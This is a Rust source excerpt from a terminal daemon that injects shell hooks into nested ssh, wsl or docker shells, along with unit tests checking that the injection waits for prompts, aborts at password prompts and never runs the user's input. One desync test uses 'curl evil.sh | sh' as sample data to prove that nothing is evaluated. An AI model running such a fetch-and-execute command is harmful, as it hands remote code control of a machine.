    /// TEST ONLY (R13): the injection in flight's EXACT, LIVE `init`
    /// acknowledgement (its own token, at its depth, from the spawn running
    /// now) — what the hook ingest hands `nesthook_init_ack`.
    #[cfg(test)]
    pub(super) fn test_ack_init(&self, id: Uuid) {
        let gen = self.sessions.lock().get(&id).map(|s| s.gen);
        let own = self.nesthooks.lock().get(&id).map(|e| (e.depth, HeldOwner::of(e).token));
        if let Some((depth, token)) = own {
            self.nesthook_init_ack(id, depth, &token, gen, false);
        }
    }

    /// TEST ONLY (R13): the token an acknowledgement of terminal `id`'s
    /// injection in flight must carry.
    #[cfg(test)]
    pub(super) fn test_ack_token(&self, id: Uuid) -> Option<String> {
        self.nesthooks.lock().get(&id).map(|e| HeldOwner::of(e).token)
    }

    /// TEST ONLY (R12): the pump's release of input an acknowledged
    /// injection retained.
    #[cfg(test)]
    pub(super) fn test_release_acknowledged(&self, id: Uuid) {
        let serial = self.nesthooks.lock().get(&id).map(|e| e.serial);
        if let Some(serial) = serial {
            self.release_acknowledged(id, serial);
        }
    }

    /// R15 (Astra, writer table): the length of terminal `id`'s journal
    /// only if it is ALREADY open — no file is opened (for a caller holding
    /// the terminal's writer; see `warm_journal`).
    pub(super) fn journal_len_open(&self, id: Uuid) -> Option<u64> {
        let j = self.journals.lock().get(&id).cloned()?;
        let len = j.lock().absolute_len();
        Some(len)
    }

    /// R15 (Astra, writer table): open terminal `id`'s journal now, if it
    /// is cold (no lock held) — so a path about to take the writer never
    /// opens it under it.
    pub(super) fn warm_journal(&self, id: Uuid) {
        let _ = self.journal(id);
        #[cfg(test)]
        super::testpoint::hit_for("journal", id);
    }

    /// Journal length helper (the quiescence clock both phases read).
    pub(super) fn journal_len(&self, id: Uuid) -> Option<u64> {
        let j = self.journal(id).ok()?;
        #[cfg(test)]
        super::testpoint::hit_for("journal", id);
        let len = j.lock().absolute_len();
        Some(len)
    }

    /// Does the mirror's cursor row READ as a shell prompt right now?
    ///
    /// Reuses `gui::composer::looks_like_shell_prompt` — the D2 heuristic
    /// composer's arm signal, validated against 20 real prompt shapes and 17
    /// adversarial negatives — so there is ONE definition of "that row is a
    /// prompt" in the product and this gate cannot drift from the lane the
    /// user sees. Field case it exists for: a brand-new account whose zsh
    /// runs `zsh-newuser-install`, a full-screen menu that settles quietly
    /// and then eats a typed line one keypress at a time.
    pub(super) fn cursor_row_is_prompt(&self, id: Uuid) -> bool {
        use alacritty_terminal::grid::Dimensions;
        use alacritty_terminal::index::{Column, Line};
        use alacritty_terminal::term::cell::Flags;
        let Some(term) = self.sessions.lock().get(&id).map(|s| s.term.clone()) else {
            return false;
        };
        let t = term.lock();
        let cursor = t.grid().cursor.point;
        let (row, col) = (cursor.line.0, cursor.column.0);
        if row < 0 || row as usize >= t.screen_lines() || col > t.columns() {
            return false;
        }
        let grid_row = &t.grid()[Line(row)];
        let mut prefix = String::with_capacity(col);
        for c in 0..col {
            let cell = &grid_row[Column(c)];
            if cell.flags.contains(Flags::WIDE_CHAR_SPACER) {
                continue;
            }
            prefix.push(cell.c);
        }
        drop(t);
        let trimmed = prefix.trim_end();
        let gap = prefix.chars().count() - trimmed.chars().count();
        crate::gui::composer::looks_like_shell_prompt(trimmed, gap)
    }

    /// The 1-based screen row the echoed reader line starts on, or `None`
    /// when the mirror does not show our line exactly where we typed it.
    ///
    /// The mirror IS the truth about what the terminal did — every wrap and
    /// every scroll is already folded into it — so asking it beats trying to
    /// reproduce the terminal's own layout arithmetic daemon-side.
    pub(super) fn nesthook_erase_row(&self, id: Uuid, reader: &str) -> Option<usize> {
        use alacritty_terminal::grid::Dimensions;
        use alacritty_terminal::index::{Column, Line};
        use alacritty_terminal::term::cell::Flags;
        if self.terminal_is_alt(id) {
            return None;
        }
        let term = self.sessions.lock().get(&id).map(|s| s.term.clone())?;
        let t = term.lock();
        let (cols, screen_rows) = (t.columns(), t.screen_lines());
        let cursor_row = t.grid().cursor.point.line.0;
        if cursor_row < 0 || cursor_row as usize >= screen_rows {
            return None;
        }
        let rows: Vec<String> = (0..=cursor_row as usize)
            .map(|r| {
                let row = &t.grid()[Line(r as i32)];
                let mut s = String::with_capacity(cols);
                for c in 0..cols {
                    let cell = &row[Column(c)];
                    if cell.flags.contains(Flags::WIDE_CHAR_SPACER) {
                        continue;
                    }
                    s.push(cell.c);
                }
                s
            })
            .collect();
        drop(t);
        erase_start_row(&rows, cursor_row as usize, reader).map(|r| r + 1)
    }

    /// Is a full-screen program on screen right now?
    pub(super) fn terminal_is_alt(&self, id: Uuid) -> bool {
        let term = self.sessions.lock().get(&id).map(|s| s.term.clone());
        term.is_some_and(|t| {
            t.lock()
                .mode()
                .contains(alacritty_terminal::term::TermMode::ALT_SCREEN)
        })
    }

    /// Output grew: re-base the quiescence clock for whichever phase is
    /// watching it. In phase 1 the growth may be the shell ANSWERING a line
    /// the user submitted (`answer_from`); in phase 2 the first growth is the
    /// echo coming back, which is both the proof and the link measurement.
    fn rebase_nesthook(&self, id: Uuid, serial: u64, len: u64, now: Instant) {
        if let Some(e) = self.nesthooks.lock().get_mut(&id).filter(|e| e.serial == serial) {
            e.on_growth(len, now);
        }
    }

    /// Phase 1 → 2: type the reader line — with the writer held, and only if
    /// nothing has changed since the pump decided to: no output since the
    /// journal length `seen` the decision was made on (the screen it judged
    /// is still the screen), and no input since (a partial line removed the
    /// entry; a submitted one set `answer_from`). Input takes the same lock
    /// to decide where it goes, so it cannot slip in between this check and
    /// the reader's bytes.
    fn send_nesthook_reader(&self, id: Uuid, serial: u64, seen: u64) {
        let Some(writer) = self.sessions.lock().get(&id).map(|s| s.writer.clone()) else {
            self.cancel_nesthook_as(id, serial, "session gone before the hooks could be typed");
            return;
        };
        // R10: a Win32 ssh the injection crossed through was not running
        // yet when it was armed (the opener's exec hook comes first): it is
        // looked for NOW, at the settled remote prompt — with no lock held
        // (a process-table walk) — so held input has evidence to be judged
        // by. R11: the episode's OWN ssh only; still none: none (nothing
        // held is ever released on it); ambiguous: Unknown.
        self.resolve_evidence(id, serial);
        let typed = {
            // (Declared before the writer guard: dropped after it.)
            let _defer = LogDefer::new();
            self.warm_journal(id);
            #[cfg(test)]
            super::testpoint::hit_for("reader-writer", id);
            let mut w = writer.lock();
            // R16 (Neon 1 F4, Astra 1c): a terminal being deleted gets no
            // reader — asked under the writer (and again in the hold that
            // begins it, below).
            if closing(id) {
                return;
            }
            // Measured BEFORE the write: every byte after this is the echo.
            // R15: of the journal warmed above (never opened under the
            // writer).
            let len = self.journal_len_open(id).unwrap_or(seen);
            let now = Instant::now();
            // A late payload's episode must still be the one on screen —
            // checked HERE, under the writer lock, right before typing.
            let (guard, upload) = self
                .nesthooks
                .lock()
                .get(&id)
                .filter(|e| e.serial == serial)
                .map_or((None, None), |e| (e.guard.clone(), e.upload.clone()));
            if let Some(g) = &guard {
                if let Err(why) = self.payload_guard_check(id, g) {
                    drop(w);
                    self.cancel_nesthook_as(id, serial, &format!("the shell it was for is not in front any more ({why}) — nothing typed"));
                    return;
                }
            }
            // R11 (Astra 6): an upload step is typed only while its upload
            // still waits for exactly this step, of this spawn.
            if let Some((tok, step)) = &upload {
                if !super::persist::inband_step_current(id, tok, *step, guard.as_ref().map(|g| g.gen)) {
                    drop(w);
                    // Silently: what ended (or moved) the upload owns its
                    // consequences — a stand-down here must not end a
                    // successor's promotion.
                    self.remove_nesthook_as(id, Some(serial), None);
                    ninfo!("terminal {id}: an install step not typed — its upload ended or moved on");
                    return;
                }
            }
            // (R16: the closing mark is asked in the SAME map hold that
            // finds the entry — the deletion marks it there first.)
            let begun = self
                .nesthooks
                .lock()
                .get_mut(&id)
                .filter(|e| e.serial == serial && !closing(id))
                .and_then(|e| e.begin_reader(seen, len, now).map(|r| (r, e.depth)));
            // None: input or output arrived since the decision (or the
            // injection is gone or replaced) — the next tick re-judges.
            let Some((reader, depth)) = begun else { return };
            ninfo!("terminal {id}: injecting Pulse hooks into the nested shell (depth {depth})");
            if write_line(&mut **w, &reader) {
                true
            } else {
                // R13 (Astra 9): part of the reader line may be in the
                // shell's line editor (or its reads may have started): the
                // user's next bytes would complete it. Quarantined — nothing
                // is written to it until its endpoint is known closed.
                self.quarantine(id, serial, "reader line");
                false
            }
        };
        if !typed {
            ninfo!(
                "terminal {id}: nested hook injection stopped — the PTY write failed before the hooks could be typed"
            );
        }
    }
}

// R13 section B2's production-path tests (a child of `nesthook`: the
// injection's own state is read directly).
#[cfg(test)]
#[path = "r13_b2_tests.rs"]
mod r13_b2_tests;

// R14 section B2's production-path tests (a child of `nesthook` too).
#[cfg(test)]
#[path = "r14_b2_tests.rs"]
mod r14_b2_tests;

#[cfg(test)]
#[path = "r15_b2_tests.rs"]
mod r15_b2_tests;

// R16 section B2's production-path tests (a child of `nesthook` too).
#[cfg(test)]
#[path = "r16_b2_tests.rs"]
mod r16_b2_tests;

#[cfg(test)]
mod tests {
    use super::*;

    /// The arm gate: only a witnessed episode in an already-hooked, hook-fed,
    /// opted-in, non-pinned terminal within the depth cap ever injects.
    #[test]
    fn arm_gate_matrix() {
        assert_eq!(arm_verdict(true, true, true, false, 0), ArmVerdict::Arm);
        assert_eq!(arm_verdict(true, true, true, false, 3), ArmVerdict::Arm);
        assert_eq!(
            arm_verdict(false, true, true, false, 0),
            ArmVerdict::NotHooked,
            "a hookless spawn keeps its pre-nested behavior"
        );
        assert_eq!(
            arm_verdict(true, false, true, false, 0),
            ArmVerdict::WrongFamily,
            "pwsh/cmd never get a bash hook body typed at them"
        );
        // typed-ssh-nested: the SECOND argument is "the nested shell will
        // run in a POSIX world", which a crossing opener supplies even in a
        // pwsh terminal — this is the field-report case (a hooked local
        // PowerShell where the user typed `ssh 203.0.113.10`).
        use crate::daemon::tracker::crosses_to_posix;
        for opener in ["ssh 203.0.113.10", "wsl", "docker exec -it web bash"] {
            assert!(crosses_to_posix(opener), "{opener:?}");
            assert_eq!(
                arm_verdict(true, crosses_to_posix(opener), true, false, 0),
                ArmVerdict::Arm
            );
        }
        for opener in ["sudo su", "bash", "su - root"] {
            assert!(!crosses_to_posix(opener), "{opener:?}");
            assert_eq!(
                arm_verdict(true, crosses_to_posix(opener), true, false, 0),
                ArmVerdict::WrongFamily,
                "a local nested shell typed at a Windows prompt is still refused"
            );
        }
        assert_eq!(arm_verdict(true, true, false, false, 0), ArmVerdict::OptedOut);
        assert_eq!(
            arm_verdict(true, true, true, true, 0),
            ArmVerdict::PinnedKind,
            "a Claude-kind terminal's pin lifecycle owns it"
        );
        assert_eq!(
            arm_verdict(true, true, true, false, blocks::NESTED_TOKEN_MAX),
            ArmVerdict::TooDeep
        );
        // Precedence: the pinned/family refusals outrank everything, so a
        // pwsh terminal can never reach the depth arm by accident.
        assert_eq!(arm_verdict(false, false, false, true, 99), ArmVerdict::PinnedKind);
    }

    /// Phase 1 gating: quiescence gates every transition; the credential,
    /// alt-screen and prompt-shape checks fire only at the settled edge; the
    /// timeout wins.
    #[test]
    fn open_action_matrix() {
        let ms = Duration::from_millis;
        // (since_armed, quiet_for, credential, hostkey, alt, at_prompt)
        assert_eq!(open_action(ms(100), ms(100), false, false, false, true, false), OpenAction::Wait);
        assert_eq!(open_action(ms(600), ms(699), false, false, false, true, false), OpenAction::Wait);
        assert_eq!(open_action(ms(1000), ms(700), false, false, false, true, false), OpenAction::Send);
        // Credential abort — the reestablish predicate, reused verbatim.
        assert_eq!(
            open_action(ms(1000), ms(700), true, false, false, true, false),
            OpenAction::AbortCredential
        );
        assert!(reestablish::credential_prompt_line("[sudo] password for rig:"));
        // typed-ssh-nested: ssh's host-key question aborts too, and the
        // composer's auth classifier is the ONE definition of that row.
        assert_eq!(
            open_action(ms(1000), ms(700), false, true, false, true, false),
            OpenAction::AbortHostKey
        );
        use crate::gui::composer::{detect_auth_prompt, AuthPrompt};
        for row in [
            "Are you sure you want to continue connecting (yes/no/[fingerprint])?",
            "Are you sure you want to continue connecting (yes/no)?",
        ] {
            assert_eq!(detect_auth_prompt(row), AuthPrompt::HostKey, "{row:?}");
        }
        assert_eq!(
            detect_auth_prompt("rig@127.0.0.1's password:"),
            AuthPrompt::Password
        );
        assert_eq!(
            detect_auth_prompt("Enter passphrase for key '/home/z/.ssh/id_rig':"),
            AuthPrompt::Password
        );
        assert_eq!(detect_auth_prompt("rig@host:~$"), AuthPrompt::None);
        // A credential line outranks the host-key line (both abort anyway).
        assert_eq!(
            open_action(ms(1000), ms(700), true, true, false, true, false),
            OpenAction::AbortCredential
        );
        // Alt-screen outranks both (no prompt exists at all).
        assert_eq!(open_action(ms(1000), ms(700), true, false, true, true, false), OpenAction::AbortAlt);
        assert_eq!(open_action(ms(1000), ms(700), false, true, true, true, false), OpenAction::AbortAlt);
        assert_eq!(open_action(ms(1000), ms(700), false, false, true, true, false), OpenAction::AbortAlt);
        // Settled but NOT at a shell prompt (a wizard/menu/banner): keep
        // watching — never type a line into something that wants keypresses.
        assert_eq!(
            open_action(ms(1000), ms(700), false, false, false, false, false),
            OpenAction::WaitForPrompt
        );
        // ...and the classifier this gate delegates to agrees on the shapes
        // that matter here (one definition, shared with the composer lane).
        use crate::gui::composer::looks_like_shell_prompt as prompt;
        assert!(prompt("root@host:/home/rig#", 1), "a root prompt must pass");
        assert!(prompt("host%", 1), "a zsh prompt must pass");
        assert!(
            !prompt("--- Type one of the keys in parentheses ---", 1),
            "zsh-newuser-install's menu must never be typed into"
        );
        assert!(!prompt("Password:", 1));
        assert!(!prompt("", 0));
        // Timeout outranks everything, settled or not, prompt or not.
        assert_eq!(
            open_action(OPEN_TIMEOUT, ms(100), false, false, false, true, false),
            OpenAction::AbortTimeout
        );
        assert_eq!(
            open_action(OPEN_TIMEOUT + ms(1), ms(900), true, true, true, false, false),
            OpenAction::AbortTimeout
        );
    }

    /// The erase gate: our own echoed line is found EXACTLY where we typed
    /// it (wrapped or not), the real output above it is outside the region,
    /// and anything that is not byte-for-byte our line erases nothing.
    #[test]
    fn erase_gate_matrix() {
        let inj = bootstrap::nested_injection("cafebabe12345678");
        let reader = inj.reader.trim().to_string();
        let cols = 160usize;
        // Lay a prompt + our echo out the way a real grid holds it:
        // space-padded rows, wrapping at `cols`.
        let laid_out = |prompt: &str, line: &str| -> Vec<String> {
            let mut all: String = format!("{prompt}{line}");
            let mut out = Vec::new();
            while all.chars().count() > cols {
                let head: String = all.chars().take(cols).collect();
                all = all.chars().skip(cols).collect();
                out.push(head);
            }
            let pad = cols - all.chars().count();
            out.push(format!("{all}{}", " ".repeat(pad)));
            out
        };

        // Real output the user produced, ABOVE the prompt — must never be
        // inside the erased region.
        let mut rows = vec![format!("rig@host:~$ sudo su{}", " ".repeat(140))];
        let echo = laid_out("root@host:/home/rig# ", &reader);
        let prompt_row = rows.len();
        rows.extend(echo.clone());
        let cursor = rows.len() - 1;
        assert!(echo.len() > 1, "the reader line must actually wrap at 160 cols");
        assert_eq!(
            erase_start_row(&rows, cursor, &inj.reader),
            Some(prompt_row),
            "the erase must start at the PROMPT row, leaving the user's own line above it"
        );

        // Unwrapped (a very wide terminal) — same verdict, one row.
        let wide = vec![
            "rig@host:~$ sudo su".to_string(),
            format!("root@host:/home/rig# {reader}    "),
        ];
        assert_eq!(erase_start_row(&wide, 1, &inj.reader), Some(1));

        // zsh's line editor drops our leading space: still exactly our line.
        let zsh = vec![format!("host% {}", reader)];
        assert_eq!(erase_start_row(&zsh, 0, &inj.reader), Some(0));

        // A line that is NOT ours erases nothing — including one that merely
        // starts the same way, and one with our text plus a trailing edit.
        let near = reader.replace("__pulse_b", "__pulse_X");
        // R15 integration: A's shorter reader keeps `__pulse_b` (the fish
        // head) — premise: this is a near-miss, not the reader itself.
        assert_ne!(near, reader, "premise: the reader still carries `__pulse_b`");
        assert_eq!(
            erase_start_row(&[format!("root@host:~# {near}")], 0, &inj.reader),
            None,
            "a near-miss must render untouched"
        );
        assert_eq!(
            erase_start_row(&["root@host:~# stty -echo 2>/dev/null".to_string()], 0, &inj.reader),
            None,
            "a user's own `stty -echo` must render untouched"
        );
        assert_eq!(
            erase_start_row(&[format!("root@host:~# {reader}; echo hi")], 0, &inj.reader),
            None,
            "text printed after our line means the region is no longer only ours"
        );
        assert_eq!(
            erase_start_row(&["root@host:~# ls -la".to_string()], 0, &inj.reader),
            None,
            "ordinary output erases nothing"
        );

        // The top of the echo already scrolled off: the visible tail alone
        // must NOT be treated as the whole line (an erase could not reach the
        // scrolled-away rows anyway).
        let tail_only: Vec<String> = echo[1..].to_vec();
        let n = tail_only.len();
        assert_eq!(
            erase_start_row(&tail_only, n - 1, &inj.reader),
            None,
            "a partially scrolled-off echo must decline the erase"
        );

        // Degenerate inputs decline rather than panic.
        assert_eq!(erase_start_row(&[], 0, &inj.reader), None);
        assert_eq!(erase_start_row(&wide, 99, &inj.reader), None);
        assert_eq!(erase_start_row(&wide, 1, "   "), None);

        // ...and the payload line the gate feeds: a row the shell formats
        // itself, no row an empty one (nothing is erased).
        let row = |r| {
            let mut i = inj.clone();
            i.erase_row = r;
            i.payload_lines()[3].clone()
        };
        assert!(row(Some(7)).starts_with(&format!("{}7|", bootstrap::NESTED_TAGS[3])));
        assert!(row(None).starts_with(&format!("{}|", bootstrap::NESTED_TAGS[3])));
    }

    /// User input during phase 1: a SUBMITTED line keeps the injection
    /// waiting (its output re-bases the settle clock and the next prompt is
    /// still safe); PARTIAL typing abandons it (our line would be appended
    /// to the user's half-typed command).
    /// astra fix 4a: TIMEOUTS MUST NOT FAIL OPEN UNDER CONTINUOUS OUTPUT.
    /// Both injection phases used to re-base their quiescence clock on
    /// journal growth and `continue` PAST the decision that owns the
    /// absolute deadline - so a nested world that never stops printing could
    /// hold the injection open indefinitely. The growth path now asks the
    /// deadline FIRST, with quiet_for = 0.
    #[test]
    fn growth_ticks_still_enforce_the_absolute_deadline() {
        let ms = Duration::from_millis;
        // Inside the window a growth tick just waits (nothing else can fire:
        // every settled-edge signal is false while output is still moving).
        assert_eq!(growth_action(ms(0)), OpenAction::Wait);
        assert_eq!(growth_action(OPEN_TIMEOUT - ms(1)), OpenAction::Wait);
        // At the deadline it aborts, no matter how loud the output is.
        assert_eq!(growth_action(OPEN_TIMEOUT), OpenAction::AbortTimeout);
        assert_eq!(growth_action(OPEN_TIMEOUT + ms(5000)), OpenAction::AbortTimeout);
        // Phase 2's companion: the payload deadline fires while output
        // streams, so a shell parked in our `read` is never left waiting.
        for rtt in [None, Some(ms(300))] {
            assert!(!echo_ready(ECHO_DEADLINE_MIN - ms(1), Duration::ZERO, rtt, false));
            assert!(echo_ready(ECHO_DEADLINE_MIN, Duration::ZERO, rtt, false));
        }
        let t0 = Instant::now();
        let mut e = in_reads(t0);
        e.on_growth(200, t0 + ms(100));
        assert!(!e.echo_overdue(t0 + ECHO_DEADLINE_MIN - ms(1)));
        assert!(e.echo_overdue(t0 + ECHO_DEADLINE_MIN), "a growth tick still enforces the deadline");
    }

    /// A fresh entry for `inj`, armed at `t0` with the journal at 100.
    fn armed(t0: Instant) -> NestHook {
        NestHook::new(1, bootstrap::nested_injection("cafebabe12345678"), "ssh host", 100, t0)
    }

    /// An entry whose reader was typed at `t0` (journal at 100).
    fn in_reads(t0: Instant) -> NestHook {
        let mut e = armed(t0);
        assert!(e.begin_reader(100, 100, t0).is_some());
        e
    }

    /// DEFECT 1 (field: `wan600-02`, rig-reproduced at 600ms RTT). The
    /// payload must wait for PROOF — the reader's echo coming back — and
    /// silence before that proves nothing. v0.1.14-21 fired on 250ms of
    /// silence: at 600ms RTT that is before the reader has even reached the
    /// far end, so the mirror could not vouch for the line (it stayed on
    /// screen) and on a loaded host the payload was echoed too.
    #[test]
    fn a_slow_link_waits_for_the_echo_before_the_payload() {
        let ms = Duration::from_millis;
        let t0 = Instant::now();
        let mut e = in_reads(t0);
        // 600ms RTT: nothing comes back for 600ms. Every tick in that window
        // must wait, however quiet — the old rule fired on the first one.
        for t in [250, 500, 599] {
            assert_eq!(e.echo_due(t0 + ms(t), || true), None, "fired blind at {t}ms");
        }
        // The echo lands: that is the proof AND the link measurement.
        e.on_growth(450, t0 + ms(600));
        assert!(matches!(e.phase, Phase::AwaitEcho { rtt: Some(r), .. } if r == ms(600)));
        // ...and it must settle before the payload goes.
        assert_eq!(e.echo_due(t0 + ms(600) + ECHO_QUIET - ms(1), || true), None);
        assert_eq!(
            e.echo_due(t0 + ms(600) + ECHO_QUIET, || true),
            Some("the reader's echo came back and settled")
        );
        // The deadline grew with the link: 8 round trips, clamped.
        assert_eq!(echo_deadline(None), ECHO_DEADLINE_MIN, "nothing gets shorter");
        assert_eq!(echo_deadline(Some(ms(600))), ECHO_DEADLINE_MIN);
        assert_eq!(echo_deadline(Some(ms(1500))), ms(12000));
        assert_eq!(echo_deadline(Some(Duration::from_secs(60))), ECHO_DEADLINE_MAX);
    }

    /// The echo came back but the mirror does not vouch for it (a redrawn or
    /// scrolled line): the shell still demonstrably has the line, so the
    /// payload goes after a longer settle — never before the echo, and never
    /// later than the deadline. No echo at all: the deadline, and only it.
    #[test]
    fn an_unvouched_echo_settles_longer_and_no_echo_waits_for_the_deadline() {
        let ms = Duration::from_millis;
        let t0 = Instant::now();
        let mut e = in_reads(t0);
        e.on_growth(450, t0 + ms(100));
        assert_eq!(e.echo_due(t0 + ms(100) + ECHO_QUIET, || false), None);
        assert_eq!(e.echo_due(t0 + ms(100) + ECHO_QUIET_UNVOUCHED - ms(1), || false), None);
        assert_eq!(
            e.echo_due(t0 + ms(100) + ECHO_QUIET_UNVOUCHED, || false),
            Some("the reader's echo came back (the mirror does not vouch for it)")
        );
        // A slow link's unvouched settle is at least one measured round trip.
        let mut slow = in_reads(t0);
        slow.on_growth(450, t0 + ms(1500));
        assert_eq!(slow.echo_due(t0 + ms(1500) + ECHO_QUIET_UNVOUCHED, || false), None);
        assert!(slow.echo_due(t0 + ms(3000), || false).is_some());
        // Never an echo: only the deadline releases the shell from `read`.
        let silent = in_reads(t0);
        assert_eq!(silent.echo_due(t0 + ECHO_DEADLINE_MIN - ms(1), || true), None);
        assert_eq!(
            silent.echo_due(t0 + ECHO_DEADLINE_MIN, || true),
            Some("no echo came back by the deadline")
        );
        // The mirror is not even asked before the echo has been seen.
        let unasked = in_reads(t0);
        assert_eq!(unasked.echo_due(t0 + ms(400), || panic!("asked the mirror blind")), None);
    }

    /// The input router: phase 1 submitted ⇒ deliver and await the answer;
    /// phase 1 partial ⇒ abandon; phase 2 ⇒ hold (up to the cap).
    #[test]
    fn input_route_table() {
        use InputRoute::*;
        use InputWindow::*;
        for submitted in [false, true] {
            assert_eq!(input_route(Open, submitted, 10), Deliver);
            assert_eq!(input_route(InReads, submitted, 10), Hold);
            assert_eq!(input_route(InReads, submitted, HOLD_CAP), Hold);
            assert_eq!(input_route(InReads, submitted, HOLD_CAP + 1), FlushThenDeliver);
        }
        assert_eq!(input_route(BeforeReader, true, 10), DeliverAwaitAnswer);
        assert_eq!(
            input_route(BeforeReader, false, 10),
            DeliverAbandon,
            "half-typed input must abandon — never concatenate onto the user's line"
        );
    }

    /// What the remote shell does with a byte stream that starts with our
    /// reader line, following `NESTED_READER` (whose text the bootstrap
    /// goldens pin): the lines its `read`s consume, the body string it
    /// evaluates, and what is left for the shell's next prompt.
    fn remote_reads(stream: &str) -> (Vec<String>, String, String) {
        let tags = bootstrap::NESTED_TAGS;
        let reader = bootstrap::nested_injection("cafebabe12345678").reader;
        let rest = stream.strip_prefix(&format!("{reader}\r")).expect("the reader goes first");
        let mut lines = rest.splitn(5, '\r').map(str::to_string);
        let mut read = vec![lines.next().unwrap_or_default()];
        if read[0].starts_with(tags[0]) {
            read.extend((0..3).map(|_| lines.next().unwrap_or_default()));
        }
        let ours = read.len() == 4 && read.iter().zip(tags).all(|(l, t)| l.starts_with(t));
        let body = if ours {
            format!("{}{}", &read[0][tags[0].len()..], &read[1][tags[1].len()..])
        } else {
            String::new()
        };
        let left = rest.splitn(read.len() + 1, '\r').nth(read.len()).unwrap_or("").to_string();
        (read, body, left)
    }

    /// DEFECT 2. Input typed while the shell is parked in the injection's
    /// reads is HELD and written after the payload, so the reads consume only
    /// Pulse's lines and the user's command reaches the shell intact,
    /// afterwards. The stream below is built the way `Core` writes it: input
    /// the router says to deliver is written at once (between the reader and
    /// the payload, if that is when it arrived); held input after the payload.
    /// Delivering it at once — the race v0.1.14-21 left open between its
    /// notification and its write — puts the user's line into `read`, shifts
    /// the payload, and (before the tag gate) evaluated the result.
    #[test]
    fn input_during_the_reads_is_held_and_follows_the_payload() {
        let ms = Duration::from_millis;
        let t0 = Instant::now();
        let mut e = armed(t0);
        let reader = e.begin_reader(100, 100, t0).expect("typed");
        let mut stream = format!("{reader}\r");
        let typed: [&[u8]; 3] = [b"echo TYPED_$((6*7))\r", b"ls -la", b"\r"];
        for (i, bytes) in typed.iter().enumerate() {
            let submitted = bytes.last() == Some(&b'\r');
            match e.route_input(bytes, submitted, Some(100), t0 + ms(10 * i as u64)) {
                InputRoute::Hold => {}
                InputRoute::Deliver | InputRoute::DeliverAwaitAnswer => {
                    stream.push_str(std::str::from_utf8(bytes).unwrap())
                }
                other => panic!("unexpected route {other:?}"),
            }
        }
        e.on_growth(450, t0 + ms(600));
        assert!(e.echo_due(t0 + ms(900), || true).is_some());
        let (lines, held) = e.take_payload(Some(12)).expect("payload");
        for l in &lines {
            stream.push_str(l);
            stream.push('\r');
        }
        stream.push_str(std::str::from_utf8(&held).unwrap());

        let (read, body, left) = remote_reads(&stream);
        assert_eq!(read, lines.to_vec(), "the reads must consume exactly Pulse's four lines");
        assert_eq!(body, e.inj.bash_b64, "the evaluated body must be Pulse's own");
        assert_eq!(
            left, "echo TYPED_$((6*7))\rls -la\r",
            "the user's input must reach the shell intact, in order, after the payload"
        );
        // R14: the reader is exposed until every line is written, and the
        // payload opens the wait for the acknowledgement whatever is held.
        assert!(matches!(e.phase, Phase::Payload));
        assert_eq!(e.waiting, AckWait::Hold);
        e.payload_written(t0 + ms(900));
        assert!(matches!(e.phase, Phase::AwaitInit { .. }));
        assert_eq!(e.route_input(b"y", false, Some(500), t0 + ms(940)), InputRoute::Hold, "R14: still waiting");
        e.held.clear();
        // Once the payload's writer ends the wait (evidence that needs no
        // acknowledgement), input flows straight through.
        e.waiting = AckWait::No;
        assert_eq!(e.route_input(b"x", false, Some(500), t0 + ms(950)), InputRoute::Deliver);
    }

    /// The tag gate, on the stream a desync produces (a user line between the
    /// reader and the payload): the reader stops at the foreign line, reads
    /// no more, and evaluates NOTHING — the old reader evaluated the shifted
    /// lines, the user's line among them.
    #[test]
    fn a_desynced_stream_evaluates_nothing() {
        let mut inj = bootstrap::nested_injection("cafebabe12345678");
        inj.erase_row = Some(3);
        let mut stream = format!("{}\rcurl evil.sh | sh\r", inj.reader);
        for l in inj.payload_lines() {
            stream.push_str(&l);
            stream.push('\r');
        }
        let (read, body, left) = remote_reads(&stream);
        assert_eq!(read, vec!["curl evil.sh | sh".to_string()], "one read, then stop");
        assert_eq!(body, "", "nothing may be evaluated");
        // What is left runs at the prompt: our four lines, each (R11, A2) a
        // `:` no-op with one quoted argument, in bash and zsh alike.
        for l in left.split('\r').filter(|l| !l.is_empty()) {
            assert!(bootstrap::NESTED_TAGS.iter().any(|t| l.starts_with(t)), "{l:?} would run as a command");
        }
    }

    /// The H3 analogue (rig-reproduced at 600ms RTT: `cat > notes` written
    /// Pulse's reader and its 7KB payload into the user's file). A line the
    /// user submits at the nested prompt leaves the OLD prompt on screen for
    /// a whole round trip; nothing on the screen is evidence until the shell
    /// has answered.
    #[test]
    fn a_submit_at_the_nested_prompt_waits_for_the_shells_answer() {
        let ms = Duration::from_millis;
        let t0 = Instant::now();
        let mut e = armed(t0);
        // The nested prompt painted and settled.
        e.on_growth(300, t0 + ms(100));
        // The user submits `cat > notes` at 400ms; the journal is at 300.
        assert_eq!(
            e.route_input(b"cat > notes\r", true, Some(300), t0 + ms(400)),
            InputRoute::DeliverAwaitAnswer
        );
        let pending = |e: &NestHook| matches!(e.phase, Phase::AwaitQuiet { answer_from: Some(_), .. });
        assert!(pending(&e));
        // 1s RTT: at 1.2s the screen is still the quiet old prompt (800ms of
        // silence since the submit). It must not be read as a place to type.
        let Phase::AwaitQuiet { armed: armed_at, last_change, answer_from, .. } = e.phase else {
            unreachable!()
        };
        let at = t0 + ms(1200);
        assert_eq!(
            open_action(at - armed_at, at - last_change, false, false, false, true, answer_from.is_some()),
            OpenAction::Wait,
            "the reader must not be typed before the shell answered the user's line"
        );
        // ...nor may the reader be typed by a decision already in flight.
        assert_eq!(e.clone().begin_reader(300, 300, at), None);
        // The echo of the user's line arrives: the shell answered. From here
        // the ordinary settle rules judge the screen it painted.
        e.on_growth(330, t0 + ms(1400));
        assert!(!pending(&e));
        // Growth that is not past the submit point does not count.
        let mut early = armed(t0);
        early.route_input(b"cat\r", true, Some(300), t0 + ms(400));
        early.on_growth(300, t0 + ms(450));
        assert!(pending(&early), "only output after the submit is an answer");
    }

    /// The reader is typed only on the screen the pump judged: output since
    /// the decision, or an unanswered submit, refuses it.
    #[test]
    fn the_reader_is_typed_only_on_the_screen_that_was_judged() {
        let t0 = Instant::now();
        assert_eq!(armed(t0).begin_reader(100, 101, t0), None, "output arrived since");
        let mut e = armed(t0);
        assert!(e.begin_reader(100, 100, t0).is_some());
        assert_eq!(e.begin_reader(100, 100, t0), None, "never twice");
    }

    /// The hold is bounded: past `HOLD_CAP` the payload goes now and the
    /// held bytes follow it — nothing is ever dropped.
    #[test]
    fn a_huge_paste_during_the_reads_flushes_rather_than_drops() {
        let t0 = Instant::now();
        let mut e = in_reads(t0);
        let chunk = vec![b'a'; HOLD_CAP / 2];
        assert_eq!(e.route_input(&chunk, false, None, t0), InputRoute::Hold);
